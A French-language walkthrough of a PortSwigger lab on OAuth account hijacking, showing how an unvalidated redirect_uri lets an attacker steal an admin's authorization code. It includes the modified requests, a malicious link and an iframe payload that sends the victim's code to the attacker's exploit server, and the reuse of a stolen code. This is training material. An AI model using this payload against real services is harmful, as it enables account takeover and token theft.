---
icon: key
---

# Détournement de compte OAuth via redirect\_uri

### OAuth account hijacking via redirect\_uri

{% embed url="https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri" %}

**Objectif du laboratoire**

Ce laboratoire démontre comment une mauvaise configuration du paramètre `redirect_uri` dans un flux OAuth permet à un attaquant de voler des **codes d’autorisation** associés au compte d’un autre utilisateur.

**But final :**

* Intercepter un code d’autorisation OAuth appartenant à l’utilisateur **admin**
* Utiliser ce code pour accéder à son compte
* Supprimer l’utilisateur **carlos**

**Contexte et conditions**

* Le site permet l’authentification via un fournisseur OAuth (réseau social).
* L’utilisateur **admin** :
  * Ouvre tout lien provenant de l’exploit server.
  * Possède déjà une session active auprès du fournisseur OAuth.
* Identifiants fournis :
  * Compte social de l’attaquant : `wiener:peter`

<figure><img src="../../.gitbook/assets/{FD48D7DC-AD1B-44B8-A2B9-D5821B2E0202}.png" alt=""><figcaption></figcaption></figure>

**Analyse du flux OAuth**

Lorsqu’un utilisateur se connecte via OAuth, l’application envoie une requête similaire à :

{% code overflow="wrap" %}
```http
GET /auth?client_id=sfq2p7l2s6nra7j9be87a&redirect_uri=https://0ae000760359a2b483555a77004b00b8.web-security-academy.net/oauth-callback&response_type=code&scope=openid%20profile%20email HTTP/2
```
{% endcode %}

Le point critique est que **le fournisseur OAuth n’impose aucune validation stricte du `redirect_uri`**.

{% code overflow="wrap" %}
```http
GET /auth?client_id=sfq2p7l2s6nra7j9be87a&redirect_uri=https://test.com/oauth-callback&response_type=code&scope=openid%20profile%20email HTTP/2
```
{% endcode %}

**Validation de la vulnérabilité**

En modifiant le paramètre `redirect_uri` vers un domaine arbitraire, par exemple :

```bash
redirect_uri=https://test.com/oauth-callback
```

<figure><img src="../../.gitbook/assets/{406946D8-98A3-400F-ABE7-E4D9FD190DD4}.png" alt=""><figcaption></figcaption></figure>

on observe que :

* Le fournisseur OAuth redirige bien vers ce domaine
* Le **code d’autorisation OAuth** est inclus dans l’URL de redirection

Cela confirme que le `redirect_uri` est exploitable.

**Exploitation**

L’objectif est maintenant de forcer l’admin à initier une authentification OAuth dont la redirection pointe vers **l’exploit server** de l’attaquant.

Lien OAuth malveillant utilisé :

{% code overflow="wrap" %}
```bash
https://oauth-0a0c00a60393a257834c58ce0205005b.oauth-server.net/auth?client_id=sfq2p7l2s6nra7j9be87a&redirect_uri=https://exploit-0a3d004d0323a23f836b59db014d00a8.exploit-server.net/oauth-callback&response_type=code&scope=openid%20profile%20email
```
{% endcode %}

Ce lien est intégré dans une page de l’exploit server à l’aide d’une iframe :

{% code overflow="wrap" %}
```javascript
<iframe src="https://oauth-0a0c00a60393a257834c58ce0205005b.oauth-server.net/auth?client_id=sfq2p7l2s6nra7j9be87a&redirect_uri=https://exploit-0a3d004d0323a23f836b59db014d00a8.exploit-server.net/oauth-callback&response_type=code&scope=openid%20profile%20email"></iframe>
```
{% endcode %}

**Récupération du code d’autorisation**

Lorsque l’admin ouvre la page :

* Le flux OAuth est exécuté automatiquement
* Le fournisseur OAuth redirige vers l’exploit server
* Les **logs de l’exploit server** contiennent plusieurs codes OAuth

Le **dernier code reçu** est utilisé, par exemple :

```
https://0ae000760359a2b483555a77004b00b8.web-security-academy.net/oauth-callback?code=XHqrGOew1V0hH734nwPpUv3aZg0CeFklDsu21mNyslq 
```

<figure><img src="../../.gitbook/assets/{F6979F3F-434F-4BDE-9F0F-A789F2FF8855}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{32965D97-05D8-45EC-A695-74D0B2086893}.png" alt=""><figcaption></figcaption></figure>

**Résultat**

* Le code d’autorisation est valide
* L’accès au **compte admin** est obtenu

<figure><img src="../../.gitbook/assets/{89BAE060-611A-4E1F-9B30-23D22946907E}.png" alt=""><figcaption></figcaption></figure>
